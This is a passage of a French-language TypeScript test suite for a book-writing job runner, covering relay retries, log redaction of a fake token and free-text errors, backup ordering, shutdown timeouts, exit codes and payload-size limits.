      passage: 2,
      executer: async () => {
        n += 1;
        throw new Error("jeton ghs_SECRET refusé");
      },
      attendre: async () => {},
    });
    expect(n).toBe(3);
    expect(r).toEqual({ ok: false, code: "relais_impossible" });
    expect(JSON.stringify(r)).not.toContain("ghs_SECRET");
  });
});

describe("journaux par liste blanche", () => {
  const TEMOIN = "TEXTE-TEMOIN-NE-DOIT-PAS-SORTIR";
  function capturer() {
    const lignes: unknown[][] = [];
    const base = Object.fromEntries(
      ["trace", "debug", "info", "warn", "error", "fatal"].map((n) => [
        n,
        (...a: unknown[]) => lignes.push([n, ...a]),
      ]),
    );
    return { lignes, log: journalFiltre(base as never) };
  }
  it("un message d'erreur brut, `message` ou `pausedReason` ne sortent jamais", () => {
    const { lignes, log } = capturer();
    log.error(
      {
        runId: "run-1",
        step: "E3:chapitre:1",
        err: new Error(TEMOIN),
        message: TEMOIN,
        pausedReason: TEMOIN,
        autre: TEMOIN,
        tour: 3,
      },
      "étape en échec",
    );
    expect(JSON.stringify(lignes)).not.toContain(TEMOIN);
    expect(lignes[0]).toEqual([
      "error",
      { runId: "run-1", step: "E3:chapitre:1", tour: 3 },
      "étape en échec",
    ]);
  });
  it("une erreur seule ne laisse passer que son code", () => {
    const { lignes, log } = capturer();
    log.warn(Object.assign(new Error(TEMOIN), { code: "P2002" }));
    expect(JSON.stringify(lignes)).not.toContain(TEMOIN);
    expect(lignes[0]).toEqual(["warn", { code: "P2002" }, undefined]);
  });
  it("une valeur de texte libre sous une clé autorisée est refusée", () => {
    const { lignes, log } = capturer();
    log.info({ code: `${TEMOIN} avec des espaces`, status: "done" });
    expect(JSON.stringify(lignes)).not.toContain(TEMOIN);
  });
});

describe("motif de la garde et fenêtre du forfait (PR 48, point 10)", () => {
  const demande: DemandeReserve = {
    runId: "r",
    stepKey: "E3:chapitre:1",
    promptKey: "p",
    compte: "forfait",
    model: "m",
    montantMax: 0n,
  };
  it("le motif mémorisé est remis à zéro au début de chaque étape", async () => {
    const g = creerGardeLivre(
      {
        dernierRefus: null,
        async reserver() {
          throw erreurMotif("reserve_impossible");
        },
        async solder() {},
      },
      {
        echeance: ech,
        maintenant: () => 0,
        sonde: { signal: () => false, verifier: async () => false },
      },
    );
    await g.reserver(demande).catch(() => undefined);
    expect(g.dernierMotif()).toBe("reserve_impossible");
    g.reinitialiser();
    expect(g.dernierMotif()).toBeNull();
  });

  it("stopBefore remet le motif à zéro avant chaque étape", async () => {
    let remises = 0;
    const m = moteurSimule({
      pilotages: [
        async (o) => {
          o.stopBefore("E3:1");
          o.stopBefore("E3:2");
          return termine;
        },
      ],
    });
    const d = deps(m, {
      garde: {
        dernierMotif: () => null,
        reinitialiser: () => {
          remises += 1;
        },
      },
    });
    await ecrireLivre(d, { livre: "livre-essai", commande: commande(), echeance: ech, passage: 1 });
    expect(remises).toBe(2);
  });

  it("forfait, fenêtre fermée : la raison ne dit PAS « crédits épuisés »", async () => {
    const m = moteurSimule({ pilotages: [async () => quota] });
    const r = await ecrireLivre(deps(m), {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 1,
      paiement: "forfait",
    });
    expect(r.issue).toBe("fenetre_fermee");
    expect(m.raisons).toHaveLength(1);
    expect(m.raisons[0]).not.toMatch(/crédits/i);
    expect(m.raisons[0]).toMatch(/^\[fenetre_fermee\] /);
  });

  it("api, refus sans motif : « crédits épuisés » reste dit", async () => {
    const m = moteurSimule({ pilotages: [async () => quota] });
    const r = await ecrireLivre(deps(m), {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 1,
      paiement: "api",
    });
    expect(r.issue).toBe("credits");
    expect(m.raisons[0]).toMatch(/Crédits épuisés/);
  });
});

describe("branchement de la garde du forfait (avantForfait)", () => {
  const demande = {
    stepKey: "E3:chapitre:1",
    promptKey: "E3-redacteur-chapitre",
    compte: "forfait",
    model: "opus",
    montantMax: 0n,
  };

  it("forfait : `avantForfait` passe par la garde du livre, et un refus empêche l'envoi", async () => {
    const vues: unknown[] = [];
    const garde = {
      dernierRefus: null,
      async reserver(d: unknown) {
        vues.push(d);
        throw erreurMotif("echeance");
      },
      async solder() {},
    };
    const o = brancherAvantForfait("forfait", garde);
    expect(o.avantForfait).toBeTypeOf("function");
    await expect(o.avantForfait!(demande)).rejects.toBeInstanceOf(ErreurGarde);
    expect(vues).toEqual([demande]);
  });

  it("api : aucun `avantForfait` (la passerelle facturée appelle la garde elle-même)", () => {
    const garde = { dernierRefus: null, reserver: async () => "x", solder: async () => {} };
    expect(brancherAvantForfait("api", garde)).toEqual({});
  });
});

describe("l'issue d'une attente de l'auteur ne cite jamais la raison de pause", () => {
  it("« attend_auteur » ne rend que le code, pas `pausedReason`", async () => {
    const TEMOIN = "TEXTE-LIBRE-TEMOIN";
    const m = moteurSimule({
      pilotages: [async () => ({ status: undefined, interrupted: false, failed: [] })],
      statut: () => ({ status: "paused_user", pausedReason: `[plafond] ${TEMOIN}` }),
      deja: true,
    });
    const r = await ecrireLivre(deps(m), {
      livre: "livre-essai",
      commande: commande(),
      echeance: ech,
      passage: 2,
    });
    expect(r.issue).toBe("attend_auteur");
    expect(JSON.stringify(r)).not.toContain(TEMOIN);
    expect(r.message).toBe("plafond");
  });
});

describe("arrêt forcé : le pilotage a au plus 30 secondes pour finir avant la fermeture de la base", () => {
  const entree = { livre: "livre-essai", commande: commande(), echeance: ech, passage: 1 };

  it("attend la fin du pilotage (sans attendre le délai) avant de rendre la main", async () => {
    let fini = false;
    let n = 0;
    const m = moteurSimule({
      pilotages: [
        () =>
          new Promise<ResultatPilotage>((resolve) =>
            setTimeout(() => {
              fini = true;
              resolve(coupe);
            }, 20),
          ),
      ],
      progres: () => {
        // La lecture du progrès ne doit venir qu'APRÈS la fin du pilotage.
        if (n > 0) expect(fini).toBe(true);
        return n++ * 3;
      },
    });
    const d = deps(m, {
      force: Promise.resolve() as never,
      attendre: () => new Promise<void>(() => {}),
    });
    const r = await ecrireLivre(d, entree);
    expect(fini).toBe(true);
    expect(r.issue).toBe("a_relancer");
  });

  it("ne dépasse jamais 30 secondes : un pilotage qui ne finit pas n'empêche pas de rendre la main", async () => {
    const delais: number[] = [];
    let n = 0;
    const m = moteurSimule({
      pilotages: [() => new Promise<ResultatPilotage>(() => {})],
      progres: () => n++ * 3,
    });
    const d = deps(m, {
      force: Promise.resolve() as never,
      attendre: async (ms: number) => {
        delais.push(ms);
      },
    });
    const r = await ecrireLivre(d, entree);
    expect(delais).toEqual([30_000]);
    expect(r.issue).toBe("a_relancer");
  });

  it("un pilotage qui échoue SANS arrêt forcé ne laisse aucun rejet non géré (promesse dérivée comprise)", async () => {
    const rejets: unknown[] = [];
    const ecoute = (e: unknown) => rejets.push(e);
    process.on("unhandledRejection", ecoute);
    const m = moteurSimule({
      pilotages: [() => Promise.reject(new Error("base fermée"))],
      progres: () => 0,
    });
    // PR 63, point 4 : le rejet n'est plus relancé, il devient une pause propre et une issue « panne ».
    expect((await ecrireLivre(deps(m), entree)).issue).toBe("panne");
    await new Promise((r) => setTimeout(r, 40));
    process.off("unhandledRejection", ecoute);
    expect(rejets).toEqual([]);
  });

  it("un pilotage qui échoue après l'arrêt forcé ne laisse aucun rejet non géré", async () => {
    const rejets: unknown[] = [];
    const ecoute = (e: unknown) => rejets.push(e);
    process.on("unhandledRejection", ecoute);
    let n = 0;
    const m = moteurSimule({
      pilotages: [
        () =>
          new Promise<ResultatPilotage>((_, reject) =>
            setTimeout(() => reject(new Error("fermeture de la base")), 10),
          ),
      ],
      progres: () => n++ * 3,
    });
    const d = deps(m, { force: Promise.resolve() as never, attendre: async () => {} });
    await ecrireLivre(d, entree);
    await new Promise((r) => setTimeout(r, 40));
    process.off("unhandledRejection", ecoute);
    expect(rejets).toEqual([]);
  });
});

/* ------------------------------------------------------------------------------------------
 * 3.2-b (D-194) : la sauvegarde automatique du passage, et les restes de la PR 48.
 * ---------------------------------------------------------------------------------------- */

function sauvegardeFictive(
  journal: string[],
  options: {
    ouvrirEchoue?: boolean;
    fin?: (appel: number) => boolean;
    abandonnee?: () => boolean;
  } = {},
): PortSauvegarde & {
  fins: { finale: boolean; propre: boolean }[];
  ouvertures: ({ etatNouveau?: boolean } | undefined)[];
} {
  const fins: { finale: boolean; propre: boolean }[] = [];
  const ouvertures: ({ etatNouveau?: boolean } | undefined)[] = [];
  return {
    fins,
    ouvertures,
    async ouvrir(o?: { etatNouveau?: boolean }) {
      ouvertures.push(o);
      journal.push("ouvrir");
      if (options.ouvrirEchoue === true) throw new Error("marque impossible");
    },
    demarrer: () => journal.push("demarrer"),
    arreter: async () => {
      journal.push("arreter");
    },
    abandonnee: () => options.abandonnee?.() ?? false,
    async sauvegarderFin(o) {
      fins.push(o);
      journal.push("sauvegarde");
      return options.fin?.(fins.length) ?? true;
    },
  };
}

describe("sauvegarde du passage : ouverture, minuteur, fin", () => {
  const entree = { livre: "livre-essai", commande: commande(), echeance: ech, passage: 1 };

  it("PR 63 point 3 : un refus gardé (l'écriture continue) est mis dans l'archive AVANT l'ouverture", async () => {
    const m = moteurSimule({
      pilotages: [async () => termine],
      statut: () => ({ status: "paused_quota", pausedReason: "[echeance] x" }),
    });
    m.appliquer = async () => ({
      deja: false,
      message: "Cette action n'est pas encore disponible.",
      runId: "run-1",
      refusee: true,
    });
    const s = sauvegardeFictive(m.journal);
    await ecrireLivre(deps(m, { sauvegarde: s }), entree);
    // L'état de la base a changé (la ligne de file porte le refus) : une archive fraîche d'abord.
    expect(s.ouvertures).toEqual([{ etatNouveau: true }]);
  });

  it("PR 63 point 4 : le pilotage lève : pause propre, puis sauvegarde de fin (non propre), puis erreur", async () => {
    const m = moteurSimule({
      pilotages: [
        async () => {
          throw new Error("base fermée");
        },
      ],
    });
    const s = sauvegardeFictive(m.journal);
    const d = deps(m, { sauvegarde: s });
    const r = await ecrireLivre(d, entree);
    expect(r.issue).toBe("panne");
    expect(r.message).not.toContain("base fermée");
    // Pause d'abord (la base du job), puis la sauvegarde de fin ; jamais de relais.
    expect(m.pauses).toEqual([RAISON_SANS_RELAIS]);
    const ordre = m.journal.filter((j) => ["pause", "arreter", "sauvegarde"].includes(j));
    expect(ordre).toEqual(["arreter", "pause", "sauvegarde"]);
    // Un appel a pu rester en vol : la fin ne ferme pas l'ouverture.
    expect(s.fins).toEqual([{ finale: false, propre: false }]);
    expect(d.relais).toEqual([]);
  });

  it("PR 63 point 3 : sans refus, l'ouverture n'exige pas d'archive fraîche", async () => {
    const m = moteurSimule({ pilotages: [async () => termine] });
    const s = sauvegardeFictive(m.journal);
    await ecrireLivre(deps(m, { sauvegarde: s }), entree);
    expect(s.ouvertures).toEqual([undefined]);
  });

  it("ouvre APRÈS la reprise des étapes coupées et AVANT le premier pilotage ; arrête le minuteur après", async () => {
    const m = moteurSimule({ pilotages: [async () => termine] });
    const s = sauvegardeFictive(m.journal);
    await ecrireLivre(deps(m, { sauvegarde: s }), entree);
    const ordre = m.journal.filter((j) =>
      ["recuperer", "ouvrir", "demarrer", "piloter", "arreter", "sauvegarde"].includes(j),
    );
    expect(ordre).toEqual(["recuperer", "ouvrir", "demarrer", "piloter", "arreter", "sauvegarde"]);
  });

  it("l'ouverture échoue : aucun pilotage, donc aucun appel payant", async () => {
    const m = moteurSimule({ pilotages: [async () => termine] });
    const s = sauvegardeFictive(m.journal, { ouvrirEchoue: true });
    const r = await ecrireLivre(deps(m, { sauvegarde: s }), entree);
    expect(r.issue).toBe("panne");
    expect(r.message).toBe(MESSAGE_OUVERTURE);
    expect(m.journal).not.toContain("piloter");
    expect(m.journal).not.toContain("demarrer");
  });

  it("livre fini : sauvegarde FINALE et propre ; si elle échoue, ce n'est pas un succès", async () => {
    const m = moteurSimule({ pilotages: [async () => termine] });
    const s = sauvegardeFictive(m.journal);
    const r = await ecrireLivre(deps(m, { sauvegarde: s }), entree);
    expect(r.issue).toBe("termine");
    expect(s.fins).toEqual([{ finale: true, propre: true }]);
    const m2 = moteurSimule({ pilotages: [async () => termine] });
    const r2 = await ecrireLivre(
      deps(m2, { sauvegarde: sauvegardeFictive(m2.journal, { fin: () => false }) }),
      entree,
    );
    expect(r2.issue).toBe("panne");
    expect(r2.message).toBe(MESSAGE_SAUVEGARDE);
  });

  for (const [nom, motif, issue] of [
    ["plafond", "plafond", "plafond"],
    ["commande en attente", "commande_en_attente", "commande_en_attente"],
    ["crédits épuisés", null, "credits"],
  ] as const) {
    it(`pause « ${nom} » : sauvegarde de fin ordinaire avant de rendre la main`, async () => {
      const m = moteurSimule({ pilotages: [async () => quota] });
      const s = sauvegardeFictive(m.journal);
      const r = await ecrireLivre(
        deps(m, { sauvegarde: s, garde: gardeFictive(() => motif) }),
        entree,
      );
      expect(r.issue).toBe(issue);
      expect(s.fins).toHaveLength(1);
      expect(s.fins[0]!.finale).toBe(false);
      expect(s.fins[0]!.propre).toBe(true);
    });
  }

  it("attente de l'auteur : sauvegarde de fin ordinaire", async () => {
    const m = moteurSimule({
      pilotages: [async () => coupe],
      statut: () => ({ status: "paused_user", pausedReason: "À toi de jouer." }),
    });
    const s = sauvegardeFictive(m.journal);
    const r = await ecrireLivre(deps(m, { sauvegarde: s }), entree);
    expect(r.issue).toBe("attend_auteur");
    expect(s.fins).toHaveLength(1);
  });

  it("« arrêter » : la pause est sauvegardée (le passage suivant la retrouve), sans ouverture ni pilotage", async () => {
    const m = moteurSimule({ pilotages: [async () => termine] });
    const s = sauvegardeFictive(m.journal);
    const r = await ecrireLivre(deps(m, { sauvegarde: s }), {
      ...entree,
      commande: commande({ type: "arreter" }),
    });
    expect(r.issue).toBe("arrete");
    expect(m.journal).not.toContain("piloter");
    expect(m.journal).not.toContain("ouvrir");
    expect(s.fins).toEqual([{ finale: false, propre: true }]);
  });

  it("une demande refusée ou déjà traitée ne sauvegarde rien", async () => {
    // Le run attend l'auteur (ni orphelin ni pause de relais) : la demande en double n'y change rien.
    const m = moteurSimule({
      pilotages: [async () => termine],
      deja: true,
      statut: () => ({ status: "paused_user", pausedReason: "À toi de jouer." }),
    });
    const s = sauvegardeFictive(m.journal);
    const r = await ecrireLivre(deps(m, { sauvegarde: s }), entree);
    expect(r.issue).toBe("arrete");
    expect(m.journal).not.toContain("piloter");
    expect(s.fins).toEqual([]);
  });

  it("deux échecs de suite (abandonnée) : arrêt propre, pause posée, aucun relais", async () => {
    let abandonnee = false;
    const m = moteurSimule({
      pilotages: [
        async (o) => {
          abandonnee = true;
          o.stopBefore("E3:chapitre:2");
          return coupe;
        },
      ],
      progres: (() => {
        let n = 0;
        return () => n++ * 3;
      })(),
    });
    const s = sauvegardeFictive(m.journal, { abandonnee: () => abandonnee });
    const d = deps(m, { sauvegarde: s });
    const r = await ecrireLivre(d, entree);
    expect(r.issue).toBe("panne");
    expect(r.message).toBe(MESSAGE_SAUVEGARDE);
    expect(d.relais).toEqual([]);
    expect(m.pauses).toHaveLength(1);
    expect(codeDeRaison(m.pauses[0])).toBe("sauvegarde_impossible");
  });
});

describe("relais : sauvegarder, PUIS marquer en pause, PUIS relayer (PR 48, point 6)", () => {
  const entree = { livre: "livre-essai", commande: commande(), echeance: ech, passage: 1 };

  it("limite d'étape : l'ordre est sauvegarde, pause, relais", async () => {
    let n = 0;
    const m = moteurSimule({ pilotages: [async () => coupe], progres: () => n++ * 4 });
    const s = sauvegardeFictive(m.journal);
    const d = deps(m, {
      sauvegarde: s,
      maintenant: () => ech.etape + 1,
      relayer: async (p) => {
        m.journal.push(`relais ${p}`);
      },
    });
    const r = await ecrireLivre(d, entree);
    expect(r.issue).toBe("a_relancer");
    const apresPilotage = m.journal.slice(m.journal.indexOf("piloter"));
    expect(apresPilotage.filter((j) => ["sauvegarde", "pause", "relais 2"].includes(j))).toEqual([
      "sauvegarde",
      "pause",
      "relais 2",
    ]);
    expect(s.fins).toEqual([{ finale: false, propre: true }]);
  });

  it("échéance de la garde (motif echeance) : même ordre, la raison est posée après la sauvegarde", async () => {
    let n = 0;
    const m = moteurSimule({ pilotages: [async () => quota], progres: () => n++ * 4 });
    const s = sauvegardeFictive(m.journal);
    const poses: string[] = [];
    const base = m.poserRaison.bind(m);
    m.poserRaison = async (r, raison) => {
      m.journal.push("raison");
      poses.push(raison);
      return base(r, raison);
    };
    const d = deps(m, {
      sauvegarde: s,
      garde: gardeFictive(() => "echeance"),
      relayer: async (p) => {
        m.journal.push(`relais ${p}`);
      },
    });
    await ecrireLivre(d, entree);
    const apres = m.journal.filter((j) => ["sauvegarde", "raison", "relais 2"].includes(j));
    expect(apres).toEqual(["sauvegarde", "raison", "relais 2"]);
    expect(codeDeRaison(poses[0])).toBe("echeance");
  });

  it("une sauvegarde ratée EMPÊCHE le relais : le livre est mis en pause, le relais ne part pas", async () => {
    let n = 0;
    const m = moteurSimule({ pilotages: [async () => coupe], progres: () => n++ * 4 });
    const s = sauvegardeFictive(m.journal, { fin: () => false });
    const d = deps(m, { sauvegarde: s, maintenant: () => ech.etape + 1 });
    const r = await ecrireLivre(d, entree);
    expect(d.relais).toEqual([]);
    expect(r.issue).toBe("panne");
    expect(r.message).toBe(MESSAGE_SAUVEGARDE);
    expect(m.pauses).toHaveLength(1);
    expect(codeDeRaison(m.pauses[0])).toBe("sauvegarde_impossible");
  });
});

describe("pause sans relais : la raison dit « Reprendre » (PR 48, point 1)", () => {
  const entree = { livre: "livre-essai", commande: commande(), echeance: ech };

  function raisonDe(pauses: string[], raisons: string[]): string {
    return [...pauses, ...raisons][0] ?? "";
  }

  it("sans progrès : jamais « le livre reprend seul », mais « Reprendre »", async () => {
    const m = moteurSimule({ pilotages: [async () => coupe], progres: () => 7 });
    const d = deps(m, { maintenant: () => ech.etape + 1 });
    const r = await ecrireLivre(d, { ...entree, passage: 1 });
    expect(r.issue).toBe("panne");
    expect(d.relais).toEqual([]);
    const raison = raisonDe(m.pauses, m.raisons);
    expect(raison).toMatch(/Reprendre/);
    expect(raison).not.toMatch(/reprend seul/i);
    expect(codeDeRaison(raison)).toBe("echeance_sans_relais");
  });

  it("6e passage : même raison, aucun relais", async () => {
    let n = 0;
    const m = moteurSimule({ pilotages: [async () => coupe], progres: () => n++ * 5 });
    const d = deps(m, { maintenant: () => ech.etape + 1 });
    const r = await ecrireLivre(d, { ...entree, passage: PASSAGES_MAX });
    expect(r.issue).toBe("panne");
    expect(raisonDe(m.pauses, m.raisons)).toMatch(/Reprendre/);
  });

  it("relais en échec : la raison est corrigée, le passage échoue", async () => {
    let n = 0;
    const m = moteurSimule({ pilotages: [async () => coupe], progres: () => n++ * 5 });
    const d = deps(m, {
      maintenant: () => ech.etape + 1,
      relayer: async () => {
        throw new Error("gh");
      },
    });
    const r = await ecrireLivre(d, { ...entree, passage: 1 });
    expect(r.issue).toBe("panne");
    // La première pause promettait un relais ; la dernière raison écrite ne le promet plus.
    const dernieres = [...m.pauses, ...m.raisons];
    expect(codeDeRaison(dernieres[dernieres.length - 1])).toBe("echeance_sans_relais");
  });

  it("avec relais : la raison dit que le livre reprend seul", async () => {
    let n = 0;
    const m = moteurSimule({ pilotages: [async () => coupe], progres: () => n++ * 5 });
    const d = deps(m, { maintenant: () => ech.etape + 1 });
    await ecrireLivre(d, { ...entree, passage: 1 });
    expect(codeDeRaison(raisonDe(m.pauses, m.raisons))).toBe("echeance");
    expect(raisonDe(m.pauses, m.raisons)).toMatch(/reprend seul/);
  });
});

describe("arrêt forcé à 5 h 35 : le run ne reste jamais « running » sans passage vivant (point 2)", () => {
  const entree = { livre: "livre-essai", commande: commande(), echeance: ech, passage: 1 };
  const force = { force: Promise.resolve() as never, attendre: async () => {} };

  it("sans relais possible (aucun progrès) : mis en pause avec sa raison", async () => {
    const m = moteurSimule({
      pilotages: [() => new Promise<ResultatPilotage>(() => {})],
      progres: () => 3,
    });
    const r = await ecrireLivre(deps(m, force), entree);
    expect(r.issue).toBe("panne");
    expect(m.pauses).toHaveLength(1);
    expect(codeDeRaison(m.pauses[0])).toBe("echeance_sans_relais");
  });

  it("avec relais : pause d'échéance posée aussi", async () => {
    let n = 0;
    const m = moteurSimule({
      pilotages: [() => new Promise<ResultatPilotage>(() => {})],
      progres: () => n++ * 3,
    });
    const d = deps(m, force);
    const r = await ecrireLivre(d, entree);
    expect(r.issue).toBe("a_relancer");
    expect(m.pauses).toHaveLength(1);
    expect(codeDeRaison(m.pauses[0])).toBe("echeance");
  });

  it("l'appel en vol n'est pas fini : la sauvegarde n'est PAS propre (l'ouverture reste ouverte)", async () => {
    let n = 0;
    const m = moteurSimule({
      pilotages: [() => new Promise<ResultatPilotage>(() => {})],
      progres: () => n++ * 3,
    });
    const s = sauvegardeFictive(m.journal);
    await ecrireLivre(deps(m, { ...force, sauvegarde: s }), entree);
    expect(s.fins).toEqual([{ finale: false, propre: false }]);
  });
});

describe("livre terminé avant le relais : succès et sauvegarde finale (point 3)", () => {
  const entree = { livre: "livre-essai", commande: commande(), echeance: ech, passage: 1 };

  it("la limite d'étape tombe sur la dernière étape : « termine », jamais « le livre n'avance plus »", async () => {
    const m = moteurSimule({
      pilotages: [async () => coupe],
      statut: () => ({ status: "completed", pausedReason: null }),
      progres: () => 4,
    });
    const s = sauvegardeFictive(m.journal);
    const d = deps(m, { sauvegarde: s, maintenant: () => ech.etape + 1 });
    const r = await ecrireLivre(d, entree);
    expect(r.issue).toBe("termine");
    expect(r.message).toBeUndefined();
    expect(d.relais).toEqual([]);
    expect(s.fins).toEqual([{ finale: true, propre: true }]);
  });

  it("l'arrêt forcé tombe quand le livre vient de se terminer : « termine »", async () => {
    const m = moteurSimule({
      pilotages: [() => new Promise<ResultatPilotage>(() => {})],
      statut: () => ({ status: "completed", pausedReason: null }),
      progres: () => 4,
    });
    const s = sauvegardeFictive(m.journal);
    const d = deps(m, {
      sauvegarde: s,
      force: Promise.resolve() as never,
      attendre: async () => {},
    });
    const r = await ecrireLivre(d, entree);
    expect(r.issue).toBe("termine");
    expect(s.fins.map((f) => f.finale)).toEqual([true]);
  });
});

describe("code de sortie du job (point 5)", () => {
  it("« refusee » et « panne » font échouer le job, toute autre issue reste verte", () => {
    expect(codeDeSortie("refusee")).toBe(1);
    expect(codeDeSortie("panne")).toBe(1);
    for (const issue of [
      "termine",
      "attend_auteur",
      "a_relancer",
      "commande_en_attente",
      "arrete",
      "plafond",
      "credits",
      "fenetre_fermee",
    ] as const) {
      expect(codeDeSortie(issue)).toBe(0);
    }
  });
});

describe("taille de l'envoi (D-203 §6) et plafonds de `preparer`", () => {
  const lancerCmd = (histoires: string[], extra: Record<string, unknown> = {}): string =>
    JSON.stringify({
      version: 1,
      id: "cmd-lancer-001",
      livre: "livre-essai",
      type: "lancer",
      titre: "Dormir mieux",
      sousTitre: null,
      auteur: "Camille Exemple",
      sujet: "Retrouver un sommeil réparateur",
      lecteur: "Des adultes fatigués",
      typeLivre: "guide",
      style: "conversation",
      histoires,
      longueurVisee: 40000,
      formatPapier: "6x9",
      paiement: "credits_api",
      plafondCentimes: 6000,
      ...extra,
    });
  /**
   * Une commande valide dont la taille d'envoi vaut exactement `cible` : des histoires pleines
   * (2 000 « a », au plus 30), la dernière ajustée au caractère près.
   */
  const detaille = (cible: number): string => {
    const pleines: string[] = [];
    while (tailleEnvoiGithub(lancerCmd([...pleines, "a".repeat(2000)])) < cible) {
      pleines.push("a".repeat(2000));
    }
    let r = 1;
    const faire = (n: number): string => lancerCmd([...pleines, "a".repeat(n)]);
    while (tailleEnvoiGithub(faire(r)) < cible) r += 1;
    expect(tailleEnvoiGithub(faire(r))).toBe(cible);
    return faire(r);
  };

  it("59 999 passe, 60 000 passe, 60 001 est refusé avec la phrase de la console", () => {
    for (const taille of [59_999, 60_000]) {
      const c = detaille(taille);
      expect(tailleEnvoiGithub(c)).toBe(taille);
      const r = lireEntrees({ commande: c, passage: "1" });
      expect(r.ok, JSON.stringify(r)).toBe(true);
    }
    const trop = detaille(60_001);
    expect(tailleEnvoiGithub(trop)).toBeGreaterThan(MAX_ENVOI_GITHUB);
    const r = lireEntrees({ commande: trop, passage: "1" });
    expect(r).toEqual({ ok: false, raison: MESSAGE_ENVOI_TROP_LONG });
  });

  it("une histoire pleine de guillemets et de retours à la ligne est mesurée ÉCHAPPÉE (second échappement)", () => {
    const histoire = '"\n'.repeat(1000);
    const c = lancerCmd(Array.from({ length: 9 }, () => histoire));
    // Le texte brut fait environ 36 000 ; échappé deux fois il dépasse 60 000.
    expect(c.length).toBeLessThan(60_000);
    expect(tailleEnvoiGithub(c)).toBeGreaterThan(60_000);
    expect(lireEntrees({ commande: c, passage: "1" })).toEqual({
      ok: false,
      raison: MESSAGE_ENVOI_TROP_LONG,
    });
  });

  it("plafond à 0 ou au-dessus du maximum : refusé AVANT toute tâche à secret", () => {
    const zero = lireEntrees({ commande: lancerCmd(["x"], { plafondCentimes: 0 }), passage: "1" });
    expect(zero.ok).toBe(false);
    const trop = lireEntrees({
      commande: lancerCmd(["x"], { plafondCentimes: 100_001 }),
      passage: "1",
    });
    expect(trop).toEqual({ ok: false, raison: MESSAGE_PLAFOND_MAX });
    expect(
      lireEntrees({ commande: lancerCmd(["x"], { plafondCentimes: 100_000 }), passage: "1" }).ok,
    ).toBe(true);
  });
});
